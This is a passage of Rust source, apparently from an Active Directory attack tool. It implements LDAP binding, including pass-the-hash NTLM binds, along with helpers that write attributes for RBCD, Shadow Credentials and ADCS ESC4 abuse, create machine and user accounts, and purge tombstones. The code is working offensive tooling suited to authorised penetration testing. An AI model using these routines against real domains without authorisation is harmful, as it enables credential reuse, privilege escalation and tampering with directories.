                reason: format!("GC connection failed: {e}"),
            })?;

        spawn_ldap_driver(conn);

        let bind_dn = if username.contains('\\') || username.contains('@') {
            username.to_string()
        } else {
            format!("{username}@{domain}")
        };

        let result = ldap.simple_bind(&bind_dn, password).await;

        match result {
            Ok(res) if res.rc == 0 => {
                let base_dn = String::new(); // GC uses empty base DN for forest-wide search
                info!("GC bind successful. Forest-wide search available via empty base DN.");
                Ok(LdapSession {
                    ldap: Some(ldap),
                    raw: None,
                    base_dn,
                    domain: domain.to_string(),
                    dc_ip: dc_ip.to_string(),
                    bind_type: BindType::Authenticated,
                })
            }
            Ok(res) => {
                let rc = res.rc;
                let reason = ldap_rc_to_string(rc);
                warn!("GC simple bind rejected (rc={rc}): {reason}");
                if rc == 8 || rc == 49 {
                    info!(
                        "Attempting GC SASL NTLM bind fallback (rc={rc}: {})",
                        if rc == 8 {
                            "strong auth required"
                        } else {
                            "invalid credentials — may need NTLM"
                        }
                    );
                    drop(ldap);
                    Self::connect_gc_with_sasl_ntlm(dc_ip, domain, username, password, use_tls)
                        .await
                } else {
                    Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: format!("GC bind failed (rc={rc}): {reason}"),
                    })
                }
            }
            Err(e) => {
                let err_str = e.to_string();
                if err_str.contains("Strong") || err_str.contains("strong auth") {
                    info!("GC simple bind failed with strong auth requirement, trying SASL NTLM");
                    drop(ldap);
                    Self::connect_gc_with_sasl_ntlm(dc_ip, domain, username, password, use_tls)
                        .await
                } else {
                    Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: format!("GC bind failed: {e}"),
                    })
                }
            }
        }
    }

    /// Connect to GC using SASL NTLM bind (fallback for WS2022/2025).
    async fn connect_gc_with_sasl_ntlm(
        dc_ip: &str,
        domain: &str,
        username: &str,
        password: &str,
        _use_tls: bool,
    ) -> Result<Self> {
        let port = GC_PORT;
        let addr = format!("{dc_ip}:{port}");
        info!("Connecting to GC (SASL NTLM): {addr}");

        let nt_hash = crate::proto::ntlm::nt_hash(password);
        let mut raw = RawLdapConn::connect(&addr).await?;
        raw.ntlm_bind(domain, username, &nt_hash).await?;

        // GC uses empty base DN for forest-wide search
        info!("GC SASL NTLM bind successful.");
        Ok(LdapSession {
            ldap: None,
            raw: Some(Box::new(raw)),
            base_dn: String::new(),
            domain: domain.to_string(),
            dc_ip: dc_ip.to_string(),
            bind_type: BindType::Authenticated,
        })
    }

    /// Connect anonymously to LDAP/LDAPS.
    /// Falls back to rootDSE pre-bind probe if anonymous bind is rejected.
    pub async fn connect_anonymous(dc_ip: &str, domain: &str, use_tls: bool) -> Result<Self> {
        let port = if use_tls { LDAPS_PORT } else { LDAP_PORT };
        let scheme = if use_tls { "ldaps" } else { "ldap" };
        let url = format!("{scheme}://{dc_ip}:{port}");

        info!("Connecting anonymously to LDAP: {url}");

        let settings = LdapConnSettings::new()
            .set_conn_timeout(Duration::from_secs(30))
            .set_no_tls_verify(true);
        let (conn, mut ldap) = LdapConnAsync::with_settings(settings, &url)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: url.clone(),
                reason: format!("Connection failed: {e}"),
            })?;

        spawn_ldap_driver(conn);

        let result = ldap.simple_bind("", "").await;

        match result {
            Ok(res) if res.rc == 0 => {
                let base_dn = domain_to_base_dn(domain);
                info!("Anonymous LDAP bind successful. Base DN: {base_dn}");
                Ok(LdapSession {
                    ldap: Some(ldap),
                    raw: None,
                    base_dn,
                    domain: domain.to_string(),
                    dc_ip: dc_ip.to_string(),
                    bind_type: BindType::Anonymous,
                })
            }
            Ok(res) => {
                let rc = res.rc;
                let reason = ldap_rc_to_string(rc);
                warn!("Anonymous bind rejected (rc={rc}): {reason}");

                // Fallback: try rootDSE pre-bind probe
                info!("Attempting rootDSE pre-bind probe as fallback");
                drop(ldap);
                match probe_rootdse_raw(dc_ip, use_tls).await {
                    Ok(rootdse) => {
                        let base_dn = rootdse
                            .default_naming_context
                            .clone()
                            .or_else(|| {
                                if domain.is_empty() {
                                    rootdse
                                        .dns_domain_name
                                        .clone()
                                        .map(|d| domain_to_base_dn(&d))
                                } else {
                                    None
                                }
                            })
                            .unwrap_or_else(|| domain_to_base_dn(domain));
                        info!(
                            "rootDSE probe succeeded (no bind). Domain: {:?}, Base DN: {}",
                            rootdse.dns_domain_name, base_dn
                        );
                        // Return a session with no usable ldap connection but with rootDSE info
                        Ok(LdapSession {
                            ldap: None,
                            raw: None,
                            base_dn,
                            domain: rootdse
                                .dns_domain_name
                                .unwrap_or_else(|| domain.to_string()),
                            dc_ip: dc_ip.to_string(),
                            bind_type: BindType::Anonymous,
                        })
                    }
                    Err(e) => Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: format!(
                            "Anonymous bind rejected (rc={rc}): {reason}. rootDSE probe also failed: {e}"
                        ),
                    }),
                }
            }
            Err(e) => {
                warn!("Anonymous bind connection error: {e}");
                // Try rootDSE pre-bind probe as fallback
                info!("Attempting rootDSE pre-bind probe as fallback");
                match probe_rootdse_raw(dc_ip, use_tls).await {
                    Ok(rootdse) => {
                        let base_dn = rootdse
                            .default_naming_context
                            .clone()
                            .unwrap_or_else(|| domain_to_base_dn(domain));
                        info!("rootDSE probe succeeded (no bind). Base DN: {base_dn}");
                        Ok(LdapSession {
                            ldap: None,
                            raw: None,
                            base_dn,
                            domain: rootdse
                                .dns_domain_name
                                .unwrap_or_else(|| domain.to_string()),
                            dc_ip: dc_ip.to_string(),
                            bind_type: BindType::Anonymous,
                        })
                    }
                    Err(_) => Err(OverthroneError::Ldap {
                        target: dc_ip.to_string(),
                        reason: format!("Anonymous bind failed: {e}"),
                    }),
                }
            }
        }
    }

    /// Connect and bind using an NT hash (pass-the-hash) via raw NTLM SASL over TCP.
    pub async fn connect_with_hash(
        dc_ip: &str,
        domain: &str,
        username: &str,
        nt_hash_str: &str,
        use_tls: bool,
    ) -> Result<Self> {
        let nt_hash = crate::proto::ntlm::parse_ntlm_hash(nt_hash_str).map_err(|e| {
            OverthroneError::Ldap {
                target: dc_ip.to_string(),
                reason: format!("Bad NT hash: {e}"),
            }
        })?;

        if use_tls {
            info!(
                "LDAP SASL NTLM backend has no TLS support; using port {LDAP_PORT} with NTLM \
                 signing+sealing instead of LDAPS"
            );
        }
        // Plaintext port: the NTLM SASL security layer provides both integrity
        // and confidentiality, which is what a signing-required DC demands.
        let addr = format!("{dc_ip}:{LDAP_PORT}");
        info!("Connecting to LDAP (raw/NTLM): {addr}");
        let mut raw = RawLdapConn::connect(&addr).await?;
        raw.ntlm_bind(domain, username, &nt_hash).await?;

        let base_dn = domain_to_base_dn(domain);
        info!("Raw LDAP NTLM bind successful. Base DN: {base_dn}");
        let mut session = LdapSession {
            ldap: None,
            raw: Some(Box::new(raw)),
            base_dn,
            domain: domain.to_string(),
            dc_ip: dc_ip.to_string(),
            bind_type: BindType::Authenticated,
        };
        session.refresh_base_dn_from_rootdse().await;
        Ok(session)
    }

    /// Query the RootDSE via the existing authenticated session to discover
    /// the real defaultNamingContext. Call this after bind when the domain
    /// name might be a short form (e.g. "LAINOSCP" vs "LAINOSCP.local").
    async fn refresh_base_dn_from_rootdse(&mut self) {
        // RootDSE is a single object at base ""; search it directly without paging.
        let entries = if let Some(ldap) = self.ldap.as_mut() {
            use ldap3::Scope;
            match ldap
                .search(
                    "",
                    Scope::Base,
                    "(objectClass=*)",
                    vec!["defaultNamingContext".to_string()],
                )
                .await
            {
                Ok(rs) => match rs.success() {
                    Ok((results, _)) => results.into_iter().map(SearchEntry::construct).collect(),
                    Err(e) => {
                        warn!("RootDSE probe via authenticated session failed: {e}");
                        return;
                    }
                },
                Err(e) => {
                    warn!("RootDSE probe via authenticated session failed: {e}");
                    return;
                }
            }
        } else if let Some(raw) = self.raw.as_mut() {
            match raw
                .search("", "(objectClass=*)", &["defaultNamingContext"])
                .await
            {
                Ok(e) => e,
                Err(e) => {
                    warn!("RootDSE probe via authenticated session failed: {e}");
                    return;
                }
            }
        } else {
            return;
        };
        if let Some(entry) = entries.first()
            && let Some(vals) = entry.attrs.get("defaultNamingContext")
            && let Some(real_base) = vals.first()
            && !real_base.is_empty()
            && real_base != &self.base_dn
        {
            info!(
                "RootDSE base DN correction: {} -> {}",
                self.base_dn, real_base
            );
            self.base_dn = real_base.clone();
        }
    }

    /// Unbind and close the LDAP session
    pub async fn disconnect(&mut self) -> Result<()> {
        if let Some(ldap) = self.ldap.as_mut() {
            ldap.unbind().await.map_err(|e| OverthroneError::Ldap {
                target: self.dc_ip.clone(),
                reason: format!("Unbind failed: {e}"),
            })?;
        } else if let Some(raw) = self.raw.as_mut() {
            raw.disconnect().await;
        }
        info!("LDAP session closed");
        Ok(())
    }

    /// Return the underlying `ldap3::Ldap` connection, if available.
    /// Used by advanced operations such as DirSync and FORCE_UPDATE that need
    /// direct control over controls and paging.
    pub fn raw_ldap(&mut self) -> Option<&mut ldap3::Ldap> {
        self.ldap.as_mut()
    }

    /// True when this session carries a NTLM SASL security layer, i.e. the DC
    /// accepted an integrity-protected bind. Sessions that fall back to an
    /// unsigned SASL bind are refused outright by a DC that requires signing.
    pub fn is_signed(&self) -> bool {
        self.raw.as_ref().is_some_and(|r| r.is_signed())
    }

    /// True when the SASL layer also encrypts the payloads (NTLM sealing).
    pub fn is_sealed(&self) -> bool {
        self.raw.as_ref().is_some_and(|r| r.is_sealed())
    }

    // =======================================================
    // Raw Modify Helpers (RBCD support)
    // =======================================================

    /// Replace an attribute value on a DN (raw LDAP modify-replace).
    /// Used by RBCD to write msDS-AllowedToActOnBehalfOfOtherIdentity.
    /// Sends raw bytes so binary AD attributes are written correctly.
    pub async fn modify_replace(&mut self, dn: &str, attr: &str, value: &[u8]) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!("LDAP modify-replace: dn={dn}, attr={attr}");

        // Send raw bytes -- using Mod<Vec<u8>> so the LDAP encode path
        // does not UTF-8 transform the value (binary attribute safe).
        let mut values: HashSet<Vec<u8>> = HashSet::new();
        values.insert(value.to_vec());
        let mods: Vec<Mod<Vec<u8>>> = vec![Mod::Replace(attr.as_bytes().to_vec(), values)];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-replace failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-replace rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-replace successful on {dn}");
        Ok(())
    }

    /// Delete an attribute from a DN (raw LDAP modify-delete).
    /// Used by RBCD cleanup to remove msDS-AllowedToActOnBehalfOfOtherIdentity.
    pub async fn modify_delete(&mut self, dn: &str, attr: &str) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!("LDAP modify-delete: dn={dn}, attr={attr}");

        let values = HashSet::new();
        let mods = vec![Mod::Delete(attr.to_string(), values)];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-delete failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-delete rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-delete successful on {dn}");
        Ok(())
    }

    /// Add values to an attribute on a DN (raw LDAP modify-add).
    /// Used by Shadow Credentials to write msDS-KeyCredentialLink.
    pub async fn modify_add(&mut self, dn: &str, attr: &str, values: &[String]) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!(
            "LDAP modify-add: dn={dn}, attr={attr}, {} values",
            values.len()
        );

        let value_set: HashSet<String> = values.iter().cloned().collect();
        let mods = vec![Mod::Add(attr.to_string(), value_set)];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-add failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-add rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-add successful on {dn}");
        Ok(())
    }

    /// Add a single raw binary value to an attribute on a DN (raw LDAP modify-add).
    /// Uses `Mod<Vec<u8>>` so binary AD attributes (e.g. msDS-KeyCredentialLink) are
    /// written as raw bytes rather than as UTF-8 strings.
    pub async fn modify_add_binary(&mut self, dn: &str, attr: &str, value: Vec<u8>) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!(
            "LDAP modify-add-binary: dn={dn}, attr={attr}, {} bytes",
            value.len()
        );

        let mut values: HashSet<Vec<u8>> = HashSet::new();
        values.insert(value);
        let mods: Vec<Mod<Vec<u8>>> = vec![Mod::Add(attr.as_bytes().to_vec(), values)];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-add-binary failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-add-binary rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-add-binary successful on {dn}");
        Ok(())
    }

    /// Remove specific values from an attribute on a DN (raw LDAP modify-delete-values).
    /// Used by Shadow Credentials cleanup to remove specific key credentials.
    pub async fn modify_delete_values(
        &mut self,
        dn: &str,
        attr: &str,
        values: &[String],
    ) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!(
            "LDAP modify-delete-values: dn={dn}, attr={attr}, {} values",
            values.len()
        );

        let value_set: HashSet<String> = values.iter().cloned().collect();
        let mods = vec![Mod::Delete(attr.to_string(), value_set)];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-delete-values failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-delete-values rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-delete-values successful on {dn}");
        Ok(())
    }

    /// Modify an LDAP attribute with typed operation and string values.
    /// Used by ADCS ESC4 and other modules that need proper LDAP writes
    /// with multiple string values and a selectable operation type.
    pub async fn modify_attribute(
        &mut self,
        dn: &str,
        attribute: &str,
        op: crate::adcs::esc4::ModifyOp,
        values: &[&str],
    ) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        debug!(
            "LDAP modify-attribute: dn={dn}, attr={attribute}, op={:?}, {} values",
            op,
            values.len()
        );

        let value_set: HashSet<String> = values.iter().map(|v| v.to_string()).collect();

        let mods = vec![match op {
            crate::adcs::esc4::ModifyOp::Replace => Mod::Replace(attribute.to_string(), value_set),
            crate::adcs::esc4::ModifyOp::Add => Mod::Add(attribute.to_string(), value_set),
            crate::adcs::esc4::ModifyOp::Delete => Mod::Delete(attribute.to_string(), value_set),
        }];

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Modify operations require password auth (not supported with NT hash)"
                .to_string(),
        })?;
        let result = ldap
            .modify(dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Modify-attribute failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Modify-attribute rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP modify-attribute successful on {dn}");
        Ok(())
    }

    /// Create a new computer/machine account in AD via LDAP add.
    /// Returns the DN of the created computer object.
    /// Uses the `ldap3::Ldap::add()` method with the full set of required
    /// attributes for an AD computer account (objectClass, sAMAccountName,
    /// userAccountControl, unicodePwd, servicePrincipalName).
    pub async fn add_computer(
        &mut self,
        computer_name: &str,
        password: &str,
        container_dn: Option<&str>,
    ) -> Result<String> {
        debug!("LDAP add-computer: name={computer_name}");

        let cn = computer_name.trim_end_matches('$');
        let sam_name = format!("{}${}", cn, "");
        let container = container_dn
            .map(|s| s.to_string())
            .unwrap_or_else(|| format!("CN=Computers,{}", self.base_dn));
        let computer_dn = format!("CN={cn},{container}");

        // Encode password as UTF-16LE surrounded by quotes (AD requirement)
        let quoted_pwd = format!("\"{password}\"");
        let pwd_bytes: Vec<u8> = quoted_pwd
            .encode_utf16()
            .flat_map(|c| c.to_le_bytes())
            .collect();

        use std::collections::HashSet;

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "Add-computer requires password auth (not supported with NT hash)".to_string(),
        })?;

        let mut attrs: Vec<(Vec<u8>, HashSet<Vec<u8>>)> = Vec::new();

        let mut add_attr = |name: &[u8], val: Vec<u8>| {
            let mut s = HashSet::new();
            s.insert(val);
            attrs.push((name.to_vec(), s));
        };

        add_attr(b"objectClass", b"computer".to_vec());
        add_attr(b"sAMAccountName", sam_name.as_bytes().to_vec());
        add_attr(
            b"userAccountControl",
            UAC_WORKSTATION_TRUST.to_le_bytes().to_vec(),
        );
        add_attr(b"unicodePwd", pwd_bytes);

        let result = ldap
            .add(&computer_dn, attrs)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: computer_dn.clone(),
                reason: format!("Add-computer failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: computer_dn.clone(),
                reason: format!(
                    "Add-computer rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP add-computer successful: {computer_dn}");
        Ok(computer_dn)
    }

    /// Add a generic LDAP entry with the given attributes.
    ///
    /// Each attribute value is a byte slice. The `attrs` slice contains
    /// `(attr_name, [values])` tuples following ldap3's `add` signature.
    pub async fn add_entry(&mut self, dn: &str, attrs: &[(&str, &[&[u8]])]) -> Result<()> {
        use std::collections::HashSet;

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: dn.to_string(),
            reason: "Add-entry requires password auth".to_string(),
        })?;

        let mut ldap_attrs: Vec<(Vec<u8>, HashSet<Vec<u8>>)> = Vec::new();
        for (attr_name, values) in attrs {
            let mut set = HashSet::new();
            for val in *values {
                set.insert(val.to_vec());
            }
            ldap_attrs.push((attr_name.as_bytes().to_vec(), set));
        }

        let result = ldap
            .add(dn, ldap_attrs)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Add-entry failed: {e}"),
            })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Add-entry rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP add-entry successful: {dn}");
        Ok(())
    }

    /// Search the AD Recycle Bin (`CN=Deleted Objects,<base>`) for tombstones.
    ///
    /// Sends LDAP_SERVER_SHOW_DELETED_OID (1.2.840.113556.1.4.417) with paged
    /// results (ldap3 backend) or a BER-encoded raw control (NTLM backend).
    /// Ports the NetExec 1.6.0 `tombstone` module search.
    pub async fn search_deleted_objects(&mut self) -> Result<Vec<SearchEntry>> {
        let base = format!("CN=Deleted Objects,{}", self.base_dn);
        let filter = "(isDeleted=TRUE)";

        if let Some(raw) = self.raw.as_mut() {
            let ctrl = encode_control_ber(SHOW_DELETED_OID, true, &[]);
            return raw
                .search_with_controls(&base, filter, DELETED_OBJECT_ATTRS, &[ctrl])
                .await;
        }

        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: base.clone(),
            reason: "No LDAP session available".to_string(),
        })?;
        let mut all_entries = Vec::new();
        let mut cookie: Vec<u8> = Vec::new();
        loop {
            let paged = build_paged_results_control(1000, &cookie);
            let show_deleted = RawControl {
                ctype: SHOW_DELETED_OID.to_string(),
                crit: true,
                val: None,
            };
            let search = ldap
                .with_controls(vec![paged, show_deleted])
                .search(&base, Scope::Subtree, filter, DELETED_OBJECT_ATTRS)
                .await
                .map_err(|e| OverthroneError::Ldap {
                    target: base.clone(),
                    reason: format!("Deleted objects search failed: {e}"),
                })?;
            let (rs, res) = match search.success() {
                Ok(pair) => pair,
                Err(ldap3::LdapError::LdapResult { result })
                    if result.rc == 32 || result.rc == 10 =>
                {
                    // NoSuchObject (recycle bin disabled) or referral: no entries.
                    break;
                }
                Err(e) => {
                    return Err(OverthroneError::Ldap {
                        target: base.clone(),
                        reason: format!("Deleted objects search failed: {e}"),
                    });
                }
            };
            let page_count = rs.len();
            all_entries.extend(rs.into_iter().map(SearchEntry::construct));
            cookie = extract_paged_cookie(&res.ctrls);
            if cookie.is_empty() || page_count == 0 {
                break;
            }
        }
        Ok(all_entries)
    }

    /// Restore a tombstone: remove `isDeleted` and move it back to its
    /// original DN (`<cn>,<lastKnownParent>`) with SHOW_DELETED attached.
    pub async fn restore_deleted_object(
        &mut self,
        deleted_dn: &str,
        original_dn: &str,
    ) -> Result<()> {
        use ldap3::Mod;
        use std::collections::HashSet;
        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: deleted_dn.to_string(),
            reason: "Restore requires password auth".to_string(),
        })?;
        let mods: Vec<Mod<String>> = vec![
            Mod::Delete("isDeleted".to_string(), HashSet::new()),
            Mod::Replace(
                "distinguishedName".to_string(),
                HashSet::from([original_dn.to_string()]),
            ),
        ];
        let ctrl = RawControl {
            ctype: SHOW_DELETED_OID.to_string(),
            crit: true,
            val: None,
        };
        let result = ldap
            .with_controls(vec![ctrl])
            .modify(deleted_dn, mods)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: deleted_dn.to_string(),
                reason: format!("Restore failed: {e}"),
            })?;
        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: deleted_dn.to_string(),
                reason: format!(
                    "Restore rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }
        Ok(())
    }

    /// Permanently delete a tombstone (recycle-bin purge) with SHOW_DELETED.
    pub async fn purge_deleted_object(&mut self, dn: &str) -> Result<()> {
        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: dn.to_string(),
            reason: "Tombstone delete requires password auth".to_string(),
        })?;
        let ctrl = RawControl {
            ctype: SHOW_DELETED_OID.to_string(),
            crit: true,
            val: None,
        };
        let result = ldap
            .with_controls(vec![ctrl])
            .delete(dn)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!("Delete failed: {e}"),
            })?;
        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Delete rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }
        Ok(())
    }

    /// Create an AD user under `CN=Users,<base>` (or `container_dn`) with the
    /// password set at creation time. Ports NetExec's `add-user` LDAP path.
    pub async fn add_user(
        &mut self,
        user_name: &str,
        password: &str,
        container_dn: Option<&str>,
    ) -> Result<String> {
        let container = container_dn
            .map(str::to_string)
            .unwrap_or_else(|| format!("CN=Users,{}", self.base_dn));
        let dn = format!("CN={user_name},{container}");
        let quoted = format!("\"{password}\"");
        let pwd_bytes: Vec<u8> = quoted
            .encode_utf16()
            .flat_map(|c| c.to_le_bytes())
            .collect();
        let object_classes: [&[u8]; 4] = [b"top", b"person", b"organizationalPerson", b"user"];
        let cn_vals: [&[u8]; 1] = [user_name.as_bytes()];
        let sam_vals: [&[u8]; 1] = [user_name.as_bytes()];
        let uac_vals: [&[u8]; 1] = [b"512"];
        let pwd_vals: [&[u8]; 1] = [&pwd_bytes];
        let attrs: &[(&str, &[&[u8]])] = &[
            ("objectClass", &object_classes),
            ("cn", &cn_vals),
            ("sAMAccountName", &sam_vals),
            ("userAccountControl", &uac_vals),
            ("unicodePwd", &pwd_vals),
        ];
        self.add_entry(&dn, attrs).await?;
        Ok(dn)
    }

    /// Delete an LDAP entry by DN.
    pub async fn delete_entry(&mut self, dn: &str) -> Result<()> {
        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: dn.to_string(),
            reason: "Delete-entry requires password auth".to_string(),
        })?;

        let result = ldap.delete(dn).await.map_err(|e| OverthroneError::Ldap {
            target: dn.to_string(),
            reason: format!("Delete-entry failed: {e}"),
        })?;

        if result.rc != 0 {
            return Err(OverthroneError::Ldap {
                target: dn.to_string(),
                reason: format!(
                    "Delete-entry rejected (rc={}): {}",
                    result.rc,
                    ldap_rc_to_string(result.rc)
                ),
            });
        }

        debug!("LDAP delete-entry successful: {dn}");
        Ok(())
    }

    /// Read a specific attribute from a DN
    pub async fn read_attribute(&mut self, dn: &str, attr: &str) -> Result<Vec<String>> {
        let entries = self.search_entries(dn, "(objectClass=*)", &[attr]).await?;
        if let Some(entry) = entries.first() {
            Ok(entry.attrs.get(attr).cloned().unwrap_or_default())
        } else {
            Ok(Vec::new())
        }
    }

    // =======================================================
    //  Raw Search Helper
    // =======================================================

    /// Perform an LDAP search with automatic paging (RFC 2696).
    /// Uses the Simple Paged Results Control to iterate through all results
    /// in chunks of 1000, avoiding the server's default size limit.
    /// Includes retry logic with exponential backoff for connection resets.
    async fn search_entries(
        &mut self,
        base: &str,
        filter: &str,
        attrs: &[&str],
    ) -> Result<Vec<SearchEntry>> {
        debug!("LDAP search: base={base}, filter={filter}");

        const MAX_RETRIES: u32 = 3;
        let mut last_err = None;
        for attempt in 0..=MAX_RETRIES {
            if attempt > 0 {
                let delay_ms = 500 * 2u64.pow(attempt - 1);
                warn!("LDAP search retry {attempt}/{MAX_RETRIES} after {delay_ms}ms");
                tokio::time::sleep(std::time::Duration::from_millis(delay_ms)).await;
            }
            match self.search_entries_inner(base, filter, attrs).await {
                Ok(entries) => return Ok(entries),
                Err(e) => {
                    let msg = e.to_string();
                    if msg.contains("Connection reset")
                        || msg.contains("broken pipe")
                        || msg.contains("eof")
                    {
                        warn!("LDAP connection lost: {e}");
                        // A dropped connection tears down the SASL sign/seal
                        // context too, so the bind has to be replayed before the
                        // retry can succeed.
                        if let Some(raw) = self.raw.as_mut() {
                            match raw.rebind().await {
                                Ok(()) => debug!("LDAP: re-bound after connection loss"),
                                Err(e) => warn!("LDAP: rebind after connection loss failed: {e}"),
                            }
                        }
                        last_err = Some(e);
                        continue;
                    }
                    return Err(e);
                }
            }
        }
        Err(last_err.unwrap_or_else(|| OverthroneError::Ldap {
            target: base.to_string(),
            reason: "LDAP search failed after retries".to_string(),
        }))
    }

    async fn search_entries_inner(
        &mut self,
        base: &str,
        filter: &str,
        attrs: &[&str],
    ) -> Result<Vec<SearchEntry>> {
        // -- Raw NTLM backend --
        if let Some(raw) = self.raw.as_mut() {
            let entries = raw.search(base, filter, attrs).await?;
            debug!("Raw LDAP search returned {} entries", entries.len());
            return Ok(entries);
        }

        // -- ldap3 backend (password auth) --
        let ldap = self.ldap.as_mut().ok_or_else(|| OverthroneError::Ldap {
            target: self.dc_ip.clone(),
            reason: "No LDAP session available".to_string(),
        })?;

        const PAGE_SIZE: i32 = 1000;
        let mut all_entries = Vec::new();
        let mut cookie: Vec<u8> = Vec::new();
        let mut use_paging = true;

        loop {
            let search_result = if use_paging {
                let ctrl = build_paged_results_control(PAGE_SIZE, &cookie);
                ldap.with_controls(vec![ctrl])
                    .search(base, Scope::Subtree, filter, attrs)
                    .await
                    .map_err(|e| OverthroneError::Ldap {
                        target: base.to_string(),
                        reason: format!("Search failed: {e}"),
                    })?
            } else {
                ldap.search(base, Scope::Subtree, filter, attrs)
                    .await
                    .map_err(|e| OverthroneError::Ldap {
                        target: base.to_string(),
                        reason: format!("Search failed: {e}"),
                    })?
            };

            let (rs, res) = match search_result.success() {
                Ok(result) => result,
                Err(ldap_err) => {
                    if let ldap3::LdapError::LdapResult {
                        result: ref ldap_res,
                    } = ldap_err
                    {
                        if ldap_res.rc == 10 && all_entries.is_empty() && use_paging {
                            warn!(
                                "LDAP referral on first page with paging -- retrying without paging control"
                            );
                            use_paging = false;
                            continue;
                        }
                        if ldap_res.rc == 10 {
                            warn!("LDAP referral (rc=10), returning partial results");
                            break;
                        }
                        if ldap_res.rc == 4 {
                            warn!("LDAP size limit exceeded, returning partial results");
                            break;
                        }
                        return Err(OverthroneError::Ldap {
                            target: base.to_string(),
                            reason: format!(
                                "Search error (rc={}): {}",
                                ldap_res.rc,
                                ldap_rc_to_string(ldap_res.rc)
                            ),
                        });
                    }
